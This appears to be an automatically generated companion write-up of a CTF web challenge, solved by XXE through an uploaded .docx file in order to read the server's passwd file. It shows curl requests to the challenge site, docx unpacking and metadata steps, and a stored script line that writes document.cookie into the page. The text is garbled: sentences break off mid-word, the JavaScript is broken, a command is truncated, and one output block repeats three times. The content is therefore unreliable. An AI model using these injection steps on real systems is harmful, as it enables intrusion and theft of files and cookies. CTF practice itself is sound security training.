# Document with secrets

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D3C502CA65219A89`
> Repository: Dvd848/CTFs
> Original path: 2020_Technion/Document_with_secrets.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Technion/Document_with_secrets.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xxe`
**Platform:** 2020 Technion
**Difficulty:** 

## Description

Part 6 of Imperva's challenge To be a good web application penetration tester, you need to notice the small things? What can go wrong when a file is uploaded?

## Concept

Part 6 of Imperva's challenge To be a good web application penetration tester, you need to notice the small things? What can go wrong when a file is uploaded?

## Objective

Reproduce the documented solution for Document with secrets and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl, file, exiftool, tcpdump

## Phases

### exploitation: Solution

The previous challenge's flag has left us with a hint: docx_are_xml_too_flag6_in_passwd. The bug bounty management system offers the ability to upload a report: After clicking the button, a form pops up and allows uploading a file. According to the UI, only *.docx files are allowed. When the report is displayed in the UI, the author name is displayed next to the document name: This information is retrieved from the server side: The hint says that *.docx files essentially contain XML files (a doc

```javascript
function populateTable(data) {
    // $('#bugsTable').bootstrapTable({
    //     data: datadata
    // });
    for (var i = 0; i ${docName} by ${creator}`
        }
        var row = $('' + data[i].category + '' + data[i].company + '' + bugDetails + '');
        $('#bugsTable').append(row);
    }
}
```

**Expected:** root@kali:/media/sf_CTFs/technion/Document_with_secrets# curl 'http://www.vulnet.zone/api/bugs/getBugs.php'   -H 'Connection: keep-alive'   -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.88 Safari/537.36'   -H 'Content-Type: text/plain;charset=UTF-8'   -H 'Accept: */*'   -H 'Origin: http://www.vulnet.zone'   -H 'Referer: http://www.vulnet.zone/welcome.php'   -H 'Accept-Language: en-US,en;q=0.9,he;q=0.8'   -H 'Cookie: cookies_here'   --data-binary '{"id":"320"}'   --compressed   --insecure
{"status":"succeeded","data":[{"category":"Open this select menu","company":"document.getElementById(\"bugsTable\").rows[1].cells[1].innerHTML = document.cookie; ","details":""},{"category":"Open this select menu","company":"Fake Company","details":"http:\/\/www.vulnet.zone:80\/uploads\/test.docx|Fake Author"}]}
...
root@kali:/media/sf_CTFs/technion/Document_with_secrets/attack# zip -u xxe.docx docProps/core.xml
updating: docProps/core.xml (deflated 47%)
...
root@kali:/media/sf_CTFs/technion/Document_with_secrets/attack# curl 'http://www.vulnet.zone/api/bugs/getBugs.php'   -H 'Connection: keep-alive'   -H 'User-Ag

### exploitation: Solution (command 2)

The previous challenge's flag has left us with a hint: docx_are_xml_too_flag6_in_passwd. The bug bounty management system offers the ability to upload a report: After clicking the button, a form pops up and allows uploading a file. According to the UI, only *.docx files are allowed. When the report is displayed in the UI, the author name is displayed next to the document name: This information is retrieved from the server side: The hint says that *.docx files essentially contain XML files (a doc

```bash
root@kali:/media/sf_CTFs/technion/Document_with_secrets/attack# file xxe.docx
xxe.docx: Microsoft Word 2007+
root@kali:/media/sf_CTFs/technion/Document_with_secrets/attack# exiftool xxe.docx | grep Creator
Creator                         : Fake Author
```

**Expected:** root@kali:/media/sf_CTFs/technion/Document_with_secrets# curl 'http://www.vulnet.zone/api/bugs/getBugs.php'   -H 'Connection: keep-alive'   -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.88 Safari/537.36'   -H 'Content-Type: text/plain;charset=UTF-8'   -H 'Accept: */*'   -H 'Origin: http://www.vulnet.zone'   -H 'Referer: http://www.vulnet.zone/welcome.php'   -H 'Accept-Language: en-US,en;q=0.9,he;q=0.8'   -H 'Cookie: cookies_here'   --data-binary '{"id":"320"}'   --compressed   --insecure
{"status":"succeeded","data":[{"category":"Open this select menu","company":"document.getElementById(\"bugsTable\").rows[1].cells[1].innerHTML = document.cookie; ","details":""},{"category":"Open this select menu","company":"Fake Company","details":"http:\/\/www.vulnet.zone:80\/uploads\/test.docx|Fake Author"}]}
...
root@kali:/media/sf_CTFs/technion/Document_with_secrets/attack# zip -u xxe.docx docProps/core.xml
updating: docProps/core.xml (deflated 47%)
...
root@kali:/media/sf_CTFs/technion/Document_with_secrets/attack# curl 'http://www.vulnet.zone/api/bugs/getBugs.php'   -H 'Connection: keep-alive'   -H 'User-Ag

### exploitation: Solution (command 3)

The previous challenge's flag has left us with a hint: docx_are_xml_too_flag6_in_passwd. The bug bounty management system offers the ability to upload a report: After clicking the button, a form pops up and allows uploading a file. According to the UI, only *.docx files are allowed. When the report is displayed in the UI, the author name is displayed next to the document name: This information is retrieved from the server side: The hint says that *.docx files essentially contain XML files (a doc

```bash
root@kali:/media/sf_CTFs/technion/Document_with_secrets/attack# unzip xxe.docx
Archive:  xxe.docx
  inflating: [Content_Types].xml
  inflating: _rels/.rels
  inflating: word/document.xml
  inflating: word/_rels/document.xml.rels
  inflating: word/theme/theme1.xml
  inflating: docProps/thumbnail.emf
  inflating: word/settings.xml
  inflating: word/styles.xml
  inflating: word/webSettings.xml
  inflating: word/fontTable.xml
  inflating: docProps/core.xml
  inflating: docProps/app.xml
root@kali:/media/sf_CTFs/technion/Document_with_secrets/attack# grep -rnw "Fake Author"
docProps/core.xml:2:Fake AuthorOwner92020-12-15T20:47:00Z2020-12-18T19:23:00Z
```

**Expected:** root@kali:/media/sf_CTFs/technion/Document_with_secrets# curl 'http://www.vulnet.zone/api/bugs/getBugs.php'   -H 'Connection: keep-alive'   -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.88 Safari/537.36'   -H 'Content-Type: text/plain;charset=UTF-8'   -H 'Accept: */*'   -H 'Origin: http://www.vulnet.zone'   -H 'Referer: http://www.vulnet.zone/welcome.php'   -H 'Accept-Language: en-US,en;q=0.9,he;q=0.8'   -H 'Cookie: cookies_here'   --data-binary '{"id":"320"}'   --compressed   --insecure
{"status":"succeeded","data":[{"category":"Open this select menu","company":"document.getElementById(\"bugsTable\").rows[1].cells[1].innerHTML = document.cookie; ","details":""},{"category":"Open this select menu","company":"Fake Company","details":"http:\/\/www.vulnet.zone:80\/uploads\/test.docx|Fake Author"}]}
...
root@kali:/media/sf_CTFs/technion/Document_with_secrets/attack# zip -u xxe.docx docProps/core.xml
updating: docProps/core.xml (deflated 47%)
...
root@kali:/media/sf_CTFs/technion/Document_with_secrets/attack# curl 'http://www.vulnet.zone/api/bugs/getBugs.php'   -H 'Connection: keep-alive'   -H 'User-Ag

## Source

- Repository: `Dvd848/CTFs`
- Path: `2020_Technion/Document_with_secrets.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Technion/Document_with_secrets.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
